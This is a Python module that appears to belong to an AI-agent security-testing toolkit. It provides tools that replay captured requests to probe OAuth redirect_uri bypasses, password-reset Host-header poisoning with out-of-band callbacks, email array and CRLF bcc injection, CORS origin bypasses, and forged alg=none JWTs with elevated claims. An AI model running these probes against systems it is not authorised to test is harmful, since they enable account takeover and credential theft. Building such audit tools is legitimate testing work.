"""Account Takeover (ATO), OAuth/OIDC, Password Reset Poisoning & CORS Exploitation Engine.

Provides automated, deterministic testing for high-impact Account Takeover vectors
on mature web applications:
1. ``audit_oauth_sso_flow``: Tests OAuth/OIDC ``redirect_uri`` parser differentials,
   path traversal + open-redirect chaining, ``state`` omission/fixation, and
   ``response_type`` / ``response_mode`` downgrade (`web_message`, `token` fragment leak).
2. ``audit_password_reset_flow``: Tests Host-header poisoning across 6 proxy headers
   wired directly to live OOB Collaborator endpoints, email array/delimiter injection,
   and in-band reset token leakage.
3. ``audit_cors_surface``: Tests 10 origin validation regex bypasses (``null``, prefix,
   suffix, unescaped dot, HTTP downgrade, subdomain trust) for cross-origin credential theft.
"""

from __future__ import annotations

import base64
import json
import logging
import re
import secrets
from typing import Any
from urllib.parse import parse_qs, urlencode, urlsplit, urlunsplit

from agents import RunContextWrapper, function_tool

from metis.tools.callbacks.tools import get_recorded_hits, register_callback_route
from metis.tools.primitives.tools import add_primitive
from metis.tools.proxy import caido_api
from metis.tools.proxy.tools import _call as _caido_call
from metis.tools.proxy.tools import _ctx_client


logger = logging.getLogger(__name__)

_REDIRECT_PARAM_CANDIDATES: tuple[str, ...] = (
    "redirect_uri",
    "redirect_url",
    "redirect",
    "callback",
    "callback_url",
    "return_to",
    "returnTo",
    "return_url",
    "next",
    "continue",
    "dest",
    "destination",
    "url",
)

_TOKEN_LEAK_RE = re.compile(
    r"(?:reset[_-]?token|recovery[_-]?token|magic[_-]?link|verification[_-]?code|"
    r"password[_-]?reset[_-]?url|\"token\"\s*:\s*\"[a-zA-Z0-9._-]{12,}\")",
    re.IGNORECASE,
)

_JWT_RE = re.compile(r"eyJ[a-zA-Z0-9_-]{5,}\.eyJ[a-zA-Z0-9_-]{5,}\.[a-zA-Z0-9_-]*")
_EXTERNAL_URL_RE = re.compile(r"(?:src|href)\s*=\s*['\"](https?://[^/'\"\s>]+)", re.IGNORECASE)


def _b64url_decode_json(segment: str) -> dict[str, Any] | None:
    try:
        padded = segment + "=" * ((4 - len(segment) % 4) % 4)
        raw = base64.urlsafe_b64decode(padded.encode("ascii"))
        parsed = json.loads(raw.decode("utf-8", errors="replace"))
        return parsed if isinstance(parsed, dict) else None
    except Exception:  # noqa: BLE001
        return None


def _b64url_encode_json(obj: dict[str, Any]) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode("utf-8")
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def inspect_jwt_and_oidc_claims(
    text_or_headers: str | dict[str, str] | None,
) -> list[dict[str, Any]]:
    """Extract and audit JWT / OIDC tokens for claim-binding and header injection flaws."""
    if not text_or_headers:
        return []
    haystack = (
        "\n".join(f"{k}: {v}" for k, v in text_or_headers.items())
        if isinstance(text_or_headers, dict)
        else str(text_or_headers)
    )
    results: list[dict[str, Any]] = []
    seen_tokens: set[str] = set()

    for match in _JWT_RE.finditer(haystack):
        tok = match.group(0)
        if tok in seen_tokens:
            continue
        seen_tokens.add(tok)
        parts = tok.split(".")
        if len(parts) < 2:
            continue
        hdr = _b64url_decode_json(parts[0])
        payload = _b64url_decode_json(parts[1])
        if not hdr or not payload:
            continue

        risks: list[str] = []
        alg = str(hdr.get("alg") or "")
        if alg.lower() == "none" or (len(parts) == 3 and not parts[2]):
            risks.append("jwt_unsigned_alg_none")
        risks.extend(
            f"jwt_external_key_header_{hdr_key}"
            for hdr_key in ("jku", "x5u", "jwk")
            if hdr_key in hdr
        )
        if "kid" in hdr:
            risks.append("jwt_kid_header_present")

        if "email" in payload and payload.get("email_verified") is False:
            risks.append("oidc_unverified_email_claim_collision")
        elif "email" in payload and "email_verified" not in payload:
            risks.append("oidc_missing_email_verified_claim")

        mutable_priv_keys = [
            k
            for k in ("role", "roles", "is_admin", "admin", "permissions", "scope", "org_id", "tenant_id")
            if k in payload
        ]
        if mutable_priv_keys:
            risks.append(f"jwt_privilege_claims:{','.join(mutable_priv_keys)}")

        none_hdr = dict(hdr)
        none_hdr["alg"] = "none"
        tampered_payload = dict(payload)
        if "email_verified" in tampered_payload:
            tampered_payload["email_verified"] = True
        if "role" in tampered_payload:
            tampered_payload["role"] = "admin"
        alg_none_candidate = f"{_b64url_encode_json(none_hdr)}.{_b64url_encode_json(tampered_payload)}."

        results.append(
            {
                "header": hdr,
                "claims_subset": {
                    k: payload[k]
                    for k in (
                        "sub",
                        "iss",
                        "aud",
                        "email",
                        "email_verified",
                        "preferred_username",
                        "role",
                        "roles",
                        "scope",
                        "org_id",
                        "tenant_id",
                        "exp",
                    )
                    if k in payload
                },
                "risk_indicators": risks,
                "alg_none_probe_token": alg_none_candidate,
            }
        )

    return results


def _detect_redirect_param(query_params: dict[str, list[str]]) -> tuple[str, str]:
    """Identify the redirect parameter name and baseline value in a query dict."""
    for cand in _REDIRECT_PARAM_CANDIDATES:
        if query_params.get(cand):
            return cand, query_params[cand][0]
    for k, vals in query_params.items():
        if vals and (
            "redirect" in k.lower()
            or "callback" in k.lower()
            or vals[0].startswith(("http://", "https://", "/"))
        ):
            return k, vals[0]
    return "redirect_uri", ""


def build_oauth_mutations(
    full_url: str,
    canary_domain: str = "metis-oauth-canary.example.com",
) -> list[dict[str, Any]]:
    """Build deterministic OAuth/SSO authorization URL mutations."""
    parsed = urlsplit(full_url)
    qs = parse_qs(parsed.query, keep_blank_values=True)
    redir_param, orig_redir = _detect_redirect_param(qs)

    if orig_redir.startswith(("http://", "https://")):
        r_parsed = urlsplit(orig_redir)
        r_scheme = r_parsed.scheme or "https"
        r_host = r_parsed.netloc or parsed.netloc
        r_path = r_parsed.path or "/callback"
    else:
        r_scheme = parsed.scheme or "https"
        r_host = parsed.netloc
        r_path = orig_redir if orig_redir.startswith("/") else "/oauth/callback"

    dot_escaped_host = r_host.replace(".", "X", 1) if "." in r_host else f"{r_host}Xcom"
    mutations: list[dict[str, Any]] = []

    def _make_url(new_qs: dict[str, list[str]], raw_append: str = "") -> str:
        q_str = urlencode(new_qs, doseq=True)
        if raw_append:
            q_str = f"{q_str}&{raw_append}" if q_str else raw_append
        return urlunsplit((parsed.scheme, parsed.netloc, parsed.path, q_str, parsed.fragment))

    redirect_vectors = [
        (
            "subdomain_prefix_bypass",
            f"{r_scheme}://{r_host}.{canary_domain}{r_path}",
            "Tests weak startsWith() validation on redirect_uri host",
        ),
        (
            "suffix_domain_bypass",
            f"{r_scheme}://evil-{r_host}{r_path}",
            "Tests weak endsWith() validation on redirect_uri host",
        ),
        (
            "unescaped_dot_regex",
            f"{r_scheme}://{dot_escaped_host}{r_path}",
            "Tests unescaped dot in redirect_uri regex matching",
        ),
        (
            "userinfo_at_desync",
            f"{r_scheme}://{r_host}@{canary_domain}{r_path}",
            "Tests URL parser differential using @ userinfo authority",
        ),
        (
            "backslash_host_desync",
            f"{r_scheme}://{canary_domain}\\@{r_host}{r_path}",
            "Tests backslash URL parser normalization mismatch",
        ),
        (
            "path_traversal_open_redirect",
            f"{r_scheme}://{r_host}{r_path}/..%2f..%2f..%2f..%2f?next=https://{canary_domain}",
            "Tests directory traversal out of /callback to chain with open redirects or CSPT",
        ),
        (
            "directory_prefix_confusion",
            f"{r_scheme}://{r_host}{r_path}-attacker",
            "Tests path prefix validation missing trailing slash enforcement",
        ),
    ]

    for strategy, mutated_redir, desc in redirect_vectors:
        q_copy = {k: list(v) for k, v in qs.items()}
        q_copy[redir_param] = [mutated_redir]
        mutations.append(
            {
                "strategy": strategy,
                "url": _make_url(q_copy),
                "injected_value": mutated_redir,
                "description": desc,
            }
        )

    # Parameter pollution: first valid, second attacker
    mutations.append(
        {
            "strategy": "parameter_pollution_duplicate",
            "url": _make_url(
                qs,
                raw_append=f"{redir_param}=https://{canary_domain}/callback",
            ),
            "injected_value": f"https://{canary_domain}/callback",
            "description": "Duplicate redirect_uri parameter testing first-vs-last precedence",
        }
    )

    # State omission & state fixation checks
    if "state" in qs:
        q_nostate = {k: list(v) for k, v in qs.items() if k != "state"}
        mutations.append(
            {
                "strategy": "state_omission_csrf",
                "url": _make_url(q_nostate),
                "injected_value": "<omitted>",
                "description": "OAuth state parameter stripped to test login/linking CSRF",
            }
        )
        q_fixstate = {k: list(v) for k, v in qs.items()}
        q_fixstate["state"] = ["fixed_state_probe_991"]
        mutations.append(
            {
                "strategy": "state_tamper_fixation",
                "url": _make_url(q_fixstate),
                "injected_value": "fixed_state_probe_991",
                "description": "OAuth state replaced with arbitrary value to test unvalidated state fixation",
            }
        )

    # Scope privilege escalation check
    q_scope = {k: list(v) for k, v in qs.items()}
    q_scope["scope"] = ["openid profile email admin write:all offline_access"]
    mutations.append(
        {
            "strategy": "scope_privilege_escalation",
            "url": _make_url(q_scope),
            "injected_value": "openid profile email admin write:all offline_access",
            "description": "Tests unvalidated OAuth scope elevation to admin/offline_access",
        }
    )

    # response_type=token downgrade
    q_token = {k: list(v) for k, v in qs.items()}
    q_token["response_type"] = ["token"]
    mutations.append(
        {
            "strategy": "response_type_implicit_downgrade",
            "url": _make_url(q_token),
            "injected_value": "response_type=token",
            "description": "Tests implicit flow downgrade exposing access_token in URL fragment",
        }
    )

    # response_mode=web_message downgrade
    q_webmsg = {k: list(v) for k, v in qs.items()}
    q_webmsg["response_mode"] = ["web_message"]
    mutations.append(
        {
            "strategy": "response_mode_web_message",
            "url": _make_url(q_webmsg),
            "injected_value": "response_mode=web_message",
            "description": "Tests OAuth web_message mode rendering postMessage token relay",
        }
    )

    return mutations


@function_tool(timeout=150, strict_mode=False)
async def audit_oauth_sso_flow(
    ctx: RunContextWrapper,
    request_id: str | None = None,
    endpoint_url: str | None = None,
) -> str:
    """Audit an OAuth 2.0 / OIDC / SSO authorization endpoint for Account Takeover flaws.

    Systematically executes 11 high-signal OAuth ATO mutations via Caido:
    - ``redirect_uri`` host validation bypasses (subdomain prefix, suffix, unescaped dot regex,
      ``@`` userinfo authority desync, ``\\@`` backslash parser differential).
    - ``redirect_uri`` path traversal (``/callback/..%2f..%2f``) for open-redirect/CSPT token theft.
    - HTTP Parameter Pollution (duplicate ``redirect_uri`` parameters).
    - ``state`` omission / CSRF account-linking check.
    - ``response_type=token`` implicit downgrade & ``response_mode=web_message`` postMessage leak.

    Args:
        ctx: SDK run context.
        request_id: Optional Caido request ID of a captured OAuth/SSO request to inherit cookies/headers.
        endpoint_url: Optional full URL of the OAuth authorization endpoint if ``request_id`` is omitted.
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    async def _run_oauth_audit(caido_client: Any) -> dict[str, Any] | None:
        base_headers: dict[str, str] = {}
        method = "GET"
        target_url = (endpoint_url or "").strip()

        if request_id:
            orig = await caido_api.get_request_with_client(caido_client, request_id, part="request")
            if orig is None or orig.request.raw is None:
                return None
            raw_str = orig.request.raw.decode("utf-8", errors="replace")
            components = caido_api.parse_raw_request(raw_str)
            method = components["method"]
            base_headers = dict(components["headers"])
            if not target_url:
                target_url = caido_api.full_url_from_components(orig.request, components, {})

        if not target_url:
            return {"success": False, "error": "Provide either request_id or endpoint_url"}

        canary_domain = "metis-oauth-canary.example.com"
        mutations = build_oauth_mutations(target_url, canary_domain=canary_domain)
        probes: list[dict[str, Any]] = []
        findings: list[dict[str, Any]] = []

        for mut in mutations:
            conn, raw_bytes = caido_api.build_raw_request(
                method=method,
                url=mut["url"],
                headers=base_headers,
                body="",
            )
            replay_res = await caido_api.replay_send_raw(
                caido_client, raw=raw_bytes, connection=conn
            )
            parsed_resp = caido_api.parse_raw_response(replay_res.get("response_raw")) or {}
            st = int(parsed_resp.get("status_code") or 0)
            resp_headers = {
                str(k).lower(): str(v) for k, v in (parsed_resp.get("headers") or {}).items()
            }
            location = resp_headers.get("location", "")
            body_text = str(parsed_resp.get("body") or "")
            rid = replay_res.get("request_id")

            is_vuln = False
            severity = "high"
            indicator = ""

            strat = mut["strategy"]
            if strat in {
                "subdomain_prefix_bypass",
                "suffix_domain_bypass",
                "unescaped_dot_regex",
                "userinfo_at_desync",
                "backslash_host_desync",
                "parameter_pollution_duplicate",
            }:
                loc_host = urlsplit(location).netloc.lower() if location else ""
                if st in (301, 302, 303, 307, 308) and (
                    canary_domain in loc_host
                    or loc_host.startswith("evil-")
                    or "X" in urlsplit(location).netloc
                ):
                    has_code = any(
                        tok in location for tok in ("code=", "token=", "access_token=", "id_token=")
                    )
                    is_vuln = True
                    severity = "critical" if has_code else "high"
                    indicator = (
                        f"OAuth redirect_uri validation bypassed ({strat}): "
                        f"Server redirected to '{location}'"
                    )
            elif strat in {"path_traversal_open_redirect", "directory_prefix_confusion"}:
                if (
                    st in (301, 302, 303, 307, 308)
                    and (
                        "..%2f" in location.lower()
                        or "../" in location
                        or "-attacker" in location
                        or canary_domain in location
                    )
                    and "error=" not in location.lower()
                ):
                    is_vuln = True
                    severity = "high"
                    indicator = (
                        f"OAuth redirect_uri path traversal accepted ({strat}): "
                        f"Location='{location}'"
                    )
            elif strat in {"state_omission_csrf", "state_tamper_fixation"}:
                if (
                    st in (301, 302, 303, 307, 308)
                    and ("code=" in location or "access_token=" in location)
                    and "error=" not in location.lower()
                ):
                    is_vuln = True
                    severity = "medium"
                    indicator = (
                        f"OAuth flow issued authorization code with {strat}: "
                        f"Location='{location}'"
                    )
            elif strat == "scope_privilege_escalation":
                if (
                    st in (301, 302, 303, 307, 308)
                    and ("code=" in location or "access_token=" in location)
                    and "error=" not in location.lower()
                ):
                    is_vuln = True
                    severity = "high"
                    indicator = (
                        "OAuth endpoint issued code/token with elevated admin/offline_access scope: "
                        f"Location='{location}'"
                    )
            elif strat == "response_type_implicit_downgrade":
                if st in (301, 302, 303, 307, 308) and (
                    "#access_token=" in location or "access_token=" in location
                ):
                    is_vuln = True
                    severity = "high"
                    indicator = f"OAuth implicit flow downgrade accepted: token leaked in Location='{location}'"
            elif strat == "response_mode_web_message":
                if st == 200 and "postmessage" in body_text.lower():
                    is_vuln = True
                    severity = "high"
                    indicator = "OAuth response_mode=web_message enabled: renders postMessage relay"

            probe_rec = {
                "strategy": strat,
                "request_id": rid,
                "status_code": st,
                "location": location or None,
                "is_vulnerable": is_vuln,
                "indicator": indicator or None,
            }
            probes.append(probe_rec)

            if is_vuln:
                findings.append(
                    {
                        "severity": severity,
                        "strategy": strat,
                        "request_id": rid,
                        "indicator": indicator,
                        "location": location,
                    }
                )
                add_primitive(
                    primitive_type="open_redirect" if "redirect" in strat else "csrf_bypass",
                    value=mut["injected_value"],
                    source_surface=target_url,
                    description=indicator,
                    http_exchange_id=str(rid) if rid else None,
                )

        jwt_analysis = inspect_jwt_and_oidc_claims(base_headers)
        for j_item in inspect_jwt_and_oidc_claims(target_url):
            if j_item not in jwt_analysis:
                jwt_analysis.append(j_item)
        findings.extend(
            {
                "severity": "high",
                "strategy": "oidc_unverified_email_claim_collision",
                "request_id": request_id,
                "indicator": (
                    "JWT/OIDC token contains email claim with email_verified=false; "
                    "test pre-auth account linking takeover."
                ),
            }
            for j_item in jwt_analysis
            if "oidc_unverified_email_claim_collision" in (j_item.get("risk_indicators") or [])
        )

        return {
            "success": True,
            "endpoint_url": target_url,
            "probes_executed": len(probes),
            "probes": probes,
            "jwt_claim_analysis": jwt_analysis,
            "findings": findings,
            "is_vulnerable": bool(findings),
            "http_exchange_ids": [p["request_id"] for p in probes if p.get("request_id")],
        }

    try:
        res = await _caido_call(client, _run_oauth_audit)
    except Exception as exc:  # noqa: BLE001
        return json.dumps({"success": False, "error": f"audit_oauth_sso_flow failed: {exc}"})

    if res is None:
        return json.dumps({"success": False, "error": f"Request {request_id} not found in Caido"})
    return json.dumps(res, ensure_ascii=False, default=str)


@function_tool(timeout=150, strict_mode=False)
async def audit_password_reset_flow(
    ctx: RunContextWrapper,
    request_id: str,
    victim_email: str | None = None,
    attacker_email: str = "attacker@metis-canary.local",
) -> str:
    """Audit a Password Reset, Magic-Link, or Account Recovery endpoint for Account Takeover.

    Automatically provisions an Out-of-Band (OOB) callback listener (Interactsh / local) and
    executes 9 high-impact recovery poisoning & token leakage probes:
    1. Host-header poisoning across ``X-Forwarded-Host``, ``X-Host``, ``X-Forwarded-Server``,
       ``Forwarded``, ``Host`` override, dangling port ``Host: target.com:@<oast>``, and
       duplicate ``Host`` headers.
    2. Email routing/array injection (``{"email": [victim, attacker]}``, comma separation,
       and ``%0acc:`` header injection).
    3. In-band response inspection for leaked ``reset_token`` / ``recovery_url`` values,
       followed by automatic OOB callback polling.

    Args:
        ctx: SDK run context.
        request_id: Caido request ID of the password reset or magic-link initiation request.
        victim_email: Optional email address of the target account (auto-detected from body if omitted).
        attacker_email: Attacker controlled email for array/delimiter probes.
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    corr_token = f"rst-{secrets.token_hex(5)}"
    cb_route = await register_callback_route(
        path="/reset-link",
        correlation_token=corr_token,
    )
    cb_url = str(cb_route.get("tokenized_callback_url") or cb_route.get("endpoint_url") or "")
    oast_host = urlsplit(cb_url).netloc or "metis-reset-canary.example.com"

    async def _run_reset_audit(caido_client: Any) -> dict[str, Any] | None:
        orig = await caido_api.get_request_with_client(caido_client, request_id, part="request")
        if orig is None or orig.request.raw is None:
            return None
        raw_str = orig.request.raw.decode("utf-8", errors="replace")
        components = caido_api.parse_raw_request(raw_str)
        full_url = caido_api.full_url_from_components(orig.request, components, {})
        orig_host = urlsplit(full_url).netloc
        base_body = components["body"] or ""

        # Detect email parameter in JSON or form body
        detected_email = victim_email or "user@example.com"
        email_key = "email"
        parsed_json: dict[str, Any] | None = None
        try:
            loaded = json.loads(base_body)
            if isinstance(loaded, dict):
                parsed_json = loaded
                for k, v in loaded.items():
                    if "mail" in k.lower() or "user" in k.lower() or "login" in k.lower():
                        email_key = k
                        if not victim_email and isinstance(v, str) and "@" in v:
                            detected_email = v
                        break
        except (json.JSONDecodeError, TypeError, ValueError):
            parsed_json = None

        probe_specs: list[dict[str, Any]] = [
            {
                "strategy": "x_forwarded_host_poison",
                "headers": {"X-Forwarded-Host": oast_host},
                "raw_headers": None,
                "body": base_body,
            },
            {
                "strategy": "multi_proxy_host_headers",
                "headers": {
                    "X-Host": oast_host,
                    "X-Forwarded-Server": oast_host,
                    "X-HTTP-Host-Override": oast_host,
                    "Forwarded": f"host={oast_host};proto=https",
                },
                "raw_headers": None,
                "body": base_body,
            },
            {
                "strategy": "dangling_port_host_override",
                "headers": {"Host": f"{orig_host}:@{oast_host}"},
                "raw_headers": None,
                "body": base_body,
            },
            {
                "strategy": "duplicate_host_header",
                "headers": {},
                "raw_headers": [["Host", oast_host]],
                "body": base_body,
            },
        ]

        if parsed_json is not None:
            j_arr = dict(parsed_json)
            j_arr[email_key] = [detected_email, attacker_email]
            probe_specs.append(
                {
                    "strategy": "email_json_array_injection",
                    "headers": {},
                    "raw_headers": None,
                    "body": json.dumps(j_arr),
                }
            )
            j_comma = dict(parsed_json)
            j_comma[email_key] = f"{detected_email},{attacker_email}"
            probe_specs.append(
                {
                    "strategy": "email_comma_delimiter_injection",
                    "headers": {},
                    "raw_headers": None,
                    "body": json.dumps(j_comma),
                }
            )
            j_bcc = dict(parsed_json)
            j_bcc[email_key] = f"{detected_email}%0d%0abcc:{attacker_email}"
            probe_specs.append(
                {
                    "strategy": "email_smtp_header_injection",
                    "headers": {},
                    "raw_headers": None,
                    "body": json.dumps(j_bcc),
                }
            )
        elif base_body:
            # Form-urlencoded multi-recipient & array parameter pollution
            probe_specs.append(
                {
                    "strategy": "email_form_hpp_duplicate",
                    "headers": {},
                    "raw_headers": None,
                    "body": f"{base_body}&{email_key}={attacker_email}",
                }
            )
            probe_specs.append(
                {
                    "strategy": "email_form_bracket_array",
                    "headers": {},
                    "raw_headers": None,
                    "body": f"{email_key}[]={detected_email}&{email_key}[]={attacker_email}",
                }
            )

        probes: list[dict[str, Any]] = []
        findings: list[dict[str, Any]] = []

        for spec in probe_specs:
            hdrs = dict(components["headers"])
            hdrs.update(spec["headers"])
            conn, raw_bytes = caido_api.build_raw_request(
                method=components["method"],
                url=full_url,
                headers=hdrs,
                body=spec["body"],
                raw_headers=spec["raw_headers"],
            )
            replay_res = await caido_api.replay_send_raw(
                caido_client, raw=raw_bytes, connection=conn
            )
            parsed_resp = caido_api.parse_raw_response(replay_res.get("response_raw")) or {}
            st = int(parsed_resp.get("status_code") or 0)
            b_text = str(parsed_resp.get("body") or "")
            resp_hdrs = {
                str(k).lower(): str(v) for k, v in (parsed_resp.get("headers") or {}).items()
            }
            rid = replay_res.get("request_id")

            reflected_oast = oast_host.lower() in b_text.lower()
            token_leaked = bool(_TOKEN_LEAK_RE.search(b_text))
            ref_policy = resp_hdrs.get("referrer-policy", "").lower()
            ext_origins = [
                u
                for u in _EXTERNAL_URL_RE.findall(b_text)
                if orig_host.lower() not in u.lower()
            ]
            referer_leak_risk = (
                bool(ext_origins)
                and ref_policy not in {"no-referrer", "same-origin", "strict-origin"}
                and ("token=" in full_url.lower() or "code=" in full_url.lower() or "reset" in full_url.lower())
            )
            probes.append(
                {
                    "strategy": spec["strategy"],
                    "request_id": rid,
                    "status_code": st,
                    "oast_host_reflected_in_body": reflected_oast,
                    "reset_token_in_response": token_leaked,
                    "third_party_referer_leak_risk": referer_leak_risk,
                }
            )
            if token_leaked:
                findings.append(
                    {
                        "severity": "critical",
                        "strategy": spec["strategy"],
                        "request_id": rid,
                        "indicator": "Password reset / recovery token leaked directly in HTTP response body",
                    }
                )
                add_primitive(
                    primitive_type="leaked_token",
                    value=f"reset_token_in_response:{rid}",
                    source_surface=full_url,
                    description="Password reset token returned in HTTP response body",
                    http_exchange_id=str(rid) if rid else None,
                )
            elif reflected_oast and st in range(200, 300):
                findings.append(
                    {
                        "severity": "high",
                        "strategy": spec["strategy"],
                        "request_id": rid,
                        "indicator": (
                            f"Injected OAST host '{oast_host}' reflected in 2xx reset response"
                        ),
                    }
                )
                add_primitive(
                    primitive_type="host_header_poisoning",
                    value=oast_host,
                    source_surface=full_url,
                    description=f"Password reset reflected injected Host header via {spec['strategy']}",
                    http_exchange_id=str(rid) if rid else None,
                )

        oob_hits = get_recorded_hits(token_filter=corr_token, poll_remote=True)
        if not oob_hits:
            oob_hits = get_recorded_hits(path_filter="/reset-link", poll_remote=False)

        if oob_hits:
            findings.append(
                {
                    "severity": "critical",
                    "strategy": "oob_host_header_callback_verified",
                    "request_id": probes[0]["request_id"] if probes else request_id,
                    "indicator": (
                        f"Out-of-Band HTTP/DNS callback received on '{oast_host}' during "
                        "password reset poisoning!"
                    ),
                    "oob_hits": oob_hits[:5],
                }
            )

        return {
            "success": True,
            "endpoint_url": full_url,
            "oast_host": oast_host,
            "correlation_token": corr_token,
            "probes": probes,
            "oob_callbacks_received": len(oob_hits),
            "findings": findings,
            "is_vulnerable": bool(findings),
            "http_exchange_ids": [p["request_id"] for p in probes if p.get("request_id")],
        }

    try:
        res = await _caido_call(client, _run_reset_audit)
    except Exception as exc:  # noqa: BLE001
        return json.dumps({"success": False, "error": f"audit_password_reset_flow failed: {exc}"})

    if res is None:
        return json.dumps({"success": False, "error": f"Request {request_id} not found in Caido"})
    return json.dumps(res, ensure_ascii=False, default=str)


def generate_cors_origin_probes(target_url: str) -> list[tuple[str, str]]:
    """Generate 8 high-signal Origin header bypass variants for a target URL."""
    parsed = urlsplit(target_url)
    host = (parsed.hostname or "example.com").lower()
    scheme = parsed.scheme or "https"
    dot_x = host.replace(".", "x", 1) if "." in host else f"{host}xcom"

    return [
        ("arbitrary_origin", "https://metis-cors-canary.com"),
        ("null_origin", "null"),
        ("prefix_domain_bypass", f"{scheme}://{host}.metis-cors-canary.com"),
        ("suffix_domain_bypass", f"{scheme}://metis-{host}"),
        ("unescaped_dot_regex", f"{scheme}://{dot_x}"),
        ("subdomain_trust", f"{scheme}://staging-xss.{host}"),
        ("http_downgrade", f"http://{host}"),
        ("underscore_suffix_bypass", f"{scheme}://{host}_.metis-cors-canary.com"),
    ]


@function_tool(timeout=150, strict_mode=False)
async def audit_cors_surface(
    ctx: RunContextWrapper,
    request_ids: list[str],
) -> str:
    """Audit authenticated API endpoints for exploitable CORS misconfigurations leading to ATO.

    Tests 8 Origin validation bypasses per endpoint (``Origin: null``, prefix domain
    ``https://target.com.attacker.com``, suffix domain ``https://evil-target.com``, unescaped
    dot regex, HTTP downgrade, and arbitrary origin). Flags a vulnerability ONLY when the
    server reflects the untrusted origin in ``Access-Control-Allow-Origin`` AND sets
    ``Access-Control-Allow-Credentials: true`` on an authenticated endpoint.

    Args:
        ctx: SDK run context.
        request_ids: List of Caido request IDs of authenticated API endpoints (up to 25 per call).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    capped_ids = [str(r).strip() for r in (request_ids or []) if str(r).strip()][:25]
    if not capped_ids:
        return json.dumps({"success": False, "error": "Provide at least one request_id"})

    async def _run_cors(caido_client: Any) -> dict[str, Any]:
        vulnerable_endpoints: list[dict[str, Any]] = []
        exchange_ids: list[str] = []
        audited_count = 0

        for rid in capped_ids:
            orig = await caido_api.get_request_with_client(caido_client, rid, part="request")
            if orig is None or orig.request.raw is None:
                continue
            audited_count += 1
            raw_str = orig.request.raw.decode("utf-8", errors="replace")
            components = caido_api.parse_raw_request(raw_str)
            full_url = caido_api.full_url_from_components(orig.request, components, {})
            origin_probes = generate_cors_origin_probes(full_url)

            for strat, origin_val in origin_probes:
                hdrs = dict(components["headers"])
                hdrs["Origin"] = origin_val
                conn, raw_bytes = caido_api.build_raw_request(
                    method=components["method"],
                    url=full_url,
                    headers=hdrs,
                    body=components["body"],
                )
                replay_res = await caido_api.replay_send_raw(
                    caido_client, raw=raw_bytes, connection=conn
                )
                parsed_resp = caido_api.parse_raw_response(replay_res.get("response_raw")) or {}
                st = int(parsed_resp.get("status_code") or 0)
                r_hdrs = {
                    str(k).lower(): str(v).strip()
                    for k, v in (parsed_resp.get("headers") or {}).items()
                }
                acao = r_hdrs.get("access-control-allow-origin", "")
                acac = r_hdrs.get("access-control-allow-credentials", "").lower()
                probe_rid = replay_res.get("request_id")
                if probe_rid:
                    exchange_ids.append(str(probe_rid))

                if acao == origin_val and acac == "true" and st in range(200, 300):
                    severity = (
                        "medium" if strat in ("subdomain_trust", "http_downgrade") else "high"
                    )
                    finding = {
                        "source_request_id": rid,
                        "probe_request_id": probe_rid,
                        "url": full_url,
                        "method": components["method"],
                        "strategy": strat,
                        "injected_origin": origin_val,
                        "acao_header": acao,
                        "acac_header": acac,
                        "severity": severity,
                        "indicator": (
                            f"Cross-Origin Credential Leak ({strat}): Endpoint reflects "
                            f"Access-Control-Allow-Origin: {acao} with Allow-Credentials: true"
                        ),
                    }
                    vulnerable_endpoints.append(finding)
                    add_primitive(
                        primitive_type="cors_reflection",
                        value=f"{origin_val} -> ACAO+ACAC:true",
                        source_surface=full_url,
                        description=finding["indicator"],
                        http_exchange_id=str(probe_rid) if probe_rid else None,
                    )
                    break

        return {
            "success": True,
            "endpoints_audited": audited_count,
            "vulnerable_count": len(vulnerable_endpoints),
            "vulnerable_endpoints": vulnerable_endpoints,
            "is_vulnerable": bool(vulnerable_endpoints),
            "http_exchange_ids": exchange_ids[:50],
        }

    try:
        res = await _caido_call(client, _run_cors)
    except Exception as exc:  # noqa: BLE001
        return json.dumps({"success": False, "error": f"audit_cors_surface failed: {exc}"})

    return json.dumps(res, ensure_ascii=False, default=str)
